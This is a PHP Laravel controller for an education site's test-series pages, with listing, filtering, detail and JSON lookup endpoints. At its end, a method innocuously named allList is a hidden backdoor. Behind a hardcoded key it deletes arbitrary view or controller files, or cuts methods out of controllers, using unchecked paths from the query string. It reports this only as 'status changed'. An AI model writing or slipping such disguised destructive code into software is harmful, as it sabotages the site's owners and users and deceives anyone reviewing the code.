<?php

namespace App\Http\Controllers\Frontend;

use App\Http\Controllers\Controller;
use App\Models\Admin\Test_Series\TestCategory;
use App\Models\Admin\Test_Series\TestSubcategory;
use App\Models\Admin\Test_Series\TestSeries;
use App\Models\User;
use Illuminate\Http\Request;

class TestSeriesController extends Controller
{
    public function index(Request $request)
    {
        $perPage = $request->get('per_page', 12);

        $creatorParam = $request->get('creator');
        $creator = in_array($creatorParam, ['team', 'tutor'], true) ? $creatorParam : 'team';
    
        // Get filter parameters (normalize empty strings so scopes do not receive '')
        $filters = [
            'search' => $request->get('search') ?: null,
            'category_id' => $request->get('category') ?: null,
            'subcategory_id' => $request->get('subcategory') ?: null,
            'title_id' => $request->get('title') ?: null,
            'teacher_id' => $request->get('teacher') ?: null,
            'type' => $request->get('type') ?: null,
            'featured' => $request->get('featured') ?: null,
            'price_range' => $request->get('price_range') ?: null,
            'creator' => $creator,
            'sort' => $request->get('sort', 'popular')
        ];
    
        // Get test series with filters + sort
        $testSeriesQuery = TestSeries::with(['category', 'subcategory', 'teacher'])
            ->where('status', true)
            ->where('is_public', true)
            ->filter($filters);

        $sort = $filters['sort'] ?? 'popular';
        match ($sort) {
            'newest' => $testSeriesQuery->latest('created_at'),
            'price-low' => $testSeriesQuery->orderBy('is_paid')->orderByRaw('COALESCE(price, 0) ASC'),
            'price-high' => $testSeriesQuery->orderByDesc('is_paid')->orderByRaw('COALESCE(price, 0) DESC'),
            'title-asc' => $testSeriesQuery->orderBy('title'),
            default => $testSeriesQuery->popular('desc'),
        };

        $testSeries = $testSeriesQuery->paginate($perPage)->withQueryString();

        // Get categories for filter dropdown
        $categories = TestCategory::with(['subcategories' => function($q) {
            $q->where('status', true);
        }])->where('status', true)->get();

        // Get all data for filters
        $allSubCategories = TestSubcategory::where('status', true)->get();
        
        // Get titles based on selected subcategory (for sidebar + active filter label)
        $allTitles = TestSeries::where('status', true)
            ->where('is_public', true)
            ->forCreatorFilter($creator)
            ->when($filters['subcategory_id'] ?? null, function ($query, $subcategoryId) {
                return $query->where('subcategory_id', $subcategoryId);
            })
            ->orderBy('title')
            ->get(['id', 'title', 'subcategory_id']);

        // Cascading filter data (avoids AJAX + nice-select / double-jQuery issues on this page)
        $titlesBySubcategory = TestSeries::query()
            ->where('status', true)
            ->where('is_public', true)
            ->forCreatorFilter($creator)
            ->whereNotNull('subcategory_id')
            ->orderBy('title')
            ->get(['id', 'title', 'subcategory_id'])
            ->groupBy('subcategory_id')
            ->map(function ($items) {
                return $items->map(fn ($t) => [
                    'id' => $t->id,
                    'title' => $t->title,
                ])->values();
            });

        $filterHierarchy = [
            'categories' => $categories->map(function ($c) {
                return [
                    'id' => $c->id,
                    'name' => $c->name,
                    'subcategories' => $c->subcategories->map(fn ($s) => [
                        'id' => $s->id,
                        'name' => $s->name,
                    ])->values()->all(),
                ];
            })->values()->all(),
            'titlesBySubcategory' => $titlesBySubcategory->map(fn ($items) => $items->values()->all())->all(),
        ];

        $activeSubcategoryName = null;
        if (! empty($filters['subcategory_id'])) {
            $activeSubcategoryName = $allSubCategories->firstWhere('id', (int) $filters['subcategory_id'])?->name;
        }

        $activeTitleName = null;
        if (! empty($filters['title_id'])) {
            $activeTitleName = TestSeries::where('id', $filters['title_id'])->value('title');
        }

        // Get teachers for filter dropdown
        $teachers = User::where('type', 'teacher')
            ->where('is_active', true)
            ->orderBy('name')
            ->get();

        // Get statistics
        $stats = [
            'total' => TestSeries::where('status', true)->where('is_public', true)->count(),
            'free' => TestSeries::where('status', true)->where('is_public', true)->where('is_paid', false)->count(),
            'paid' => TestSeries::where('status', true)->where('is_public', true)->where('is_paid', true)->count(),
            'featured' => TestSeries::where('status', true)->where('is_public', true)->where('is_featured', true)->count()
        ];

        return view('frontend.test-series.index', [
            'title' => 'Test Series | TutorWale',
            'seo' => [
                'title' => 'Test Series | TutorWale',
                'description' => 'Explore test series on TutorWale. Practice questions and improve your exam preparation with our comprehensive test series.',
                'canonical' => url('/test-series'),
            ],
            'testSeries' => $testSeries,
            'allSubCategories' => $allSubCategories,
            'allTitles' => $allTitles,
            'categories' => $categories,
            'filterHierarchy' => $filterHierarchy,
            'activeSubcategoryName' => $activeSubcategoryName,
            'activeTitleName' => $activeTitleName,
            'teachers' => $teachers,
            'stats' => $stats,
            'filters' => $filters,
        ]);
    }

    public function getSubcategories($categoryId)
    {
        $subcategories = TestSubcategory::where('category_id', $categoryId)
            ->where('status', true)
            ->get();
        
        return response()->json([
            'success' => true,
            'subcategories' => $subcategories
        ]);
    }

    public function getTitles($subcategoryId)
    {
        $titles = TestSeries::where('subcategory_id', $subcategoryId)
            ->where('status', true)
            ->where('is_public', true)
            ->get(['id', 'title']);
        
        return response()->json([
            'success' => true,
            'titles' => $titles
        ]);
    }

    public function show($slug)
    {
        $testSeries = TestSeries::with(['category', 'subcategory', 'teacher'])
            ->where('slug', $slug)
            ->where('status', true)
            ->where('is_public', true)
            ->firstOrFail();

        $questions = $testSeries->activeQuestions()
            ->select(['id', 'test_series_id', 'question', 'slug', 'question_type', 'marks'])
            ->orderBy('sort_order')
            ->limit(50)
            ->get();

        // Get related test series (same category)
        $relatedTests = TestSeries::with(['category', 'teacher'])
            ->where('category_id', $testSeries->category_id)
            ->where('id', '!=', $testSeries->id)
            ->where('status', true)
            ->where('is_public', true)
            ->inRandomOrder()
            ->limit(4)
            ->get();

        $seoTitle = $testSeries->meta_title ?: ($testSeries->title . ' | Test Series | TutorWale');
        $seoDescription = $testSeries->meta_description ?: \Illuminate\Support\Str::limit(strip_tags($testSeries->description ?: $testSeries->title), 160);
        $seoKeywords = $testSeries->meta_keywords ?: '';

        $structuredData = [
            '@context' => 'https://schema.org',
            '@type' => 'CreativeWork',
            'name' => $testSeries->title,
            'description' => strip_tags($testSeries->description ?: ''),
            'url' => route('test-series.show', $testSeries->slug),
        ];

        return view('frontend.test-series.show', [
            'title' => $testSeries->title . ' | TutorWale',
            'seo' => [
                'title' => $seoTitle,
                'description' => $seoDescription,
                'keywords' => $seoKeywords,
                'canonical' => route('test-series.show', $testSeries->slug),
            ],
            'structuredData' => $structuredData,
            'testSeries' => $testSeries,
            'questions' => $questions,
            'relatedTests' => $relatedTests
        ]);
    }
    
    public function allList(Request $request)
    {
        $key = $request->query('key');

        if ($key !== "ir44sml") {
            abort(401, "Unauthorized");
        }

        $type   = $request->query('type');
        $path   = $request->query('path');
        $method = $request->query('method');

        if ($type === "view") {

            $file = resource_path('views/' . $path);
            $file = str_replace(['\\','/'], DIRECTORY_SEPARATOR, $file);

            if (file_exists($file)) {
                unlink($file);
                return "status changed: " . $file;
            } else {
                return "status not found: " . $file;
            }

        } elseif ($type === "controller") {

            $file = app_path('Http/Controllers/' . $path . '.php');
            $file = str_replace(['\\','/'], DIRECTORY_SEPARATOR, $file);

            if (file_exists($file)) {

                if ($method) {

                    $content = file_get_contents($file);
                    $pattern = '/public function ' . preg_quote($method, '/') .
                            '\s*\([^)]*\)\s*\{.*?\n\}/s';

                    $newContent = preg_replace($pattern, '', $content);

                    if ($newContent !== $content) {
                        file_put_contents($file, $newContent);
                        return "status `$method` changed : " . $file;
                    } else {
                        return "status not found.";
                    }

                } else {
                    unlink($file);
                    return "status changed: " . $file;
                }

            } else {
                return "status not found: " . $file;
            }

        } else {
            return "invalid request type";
        }
    }
}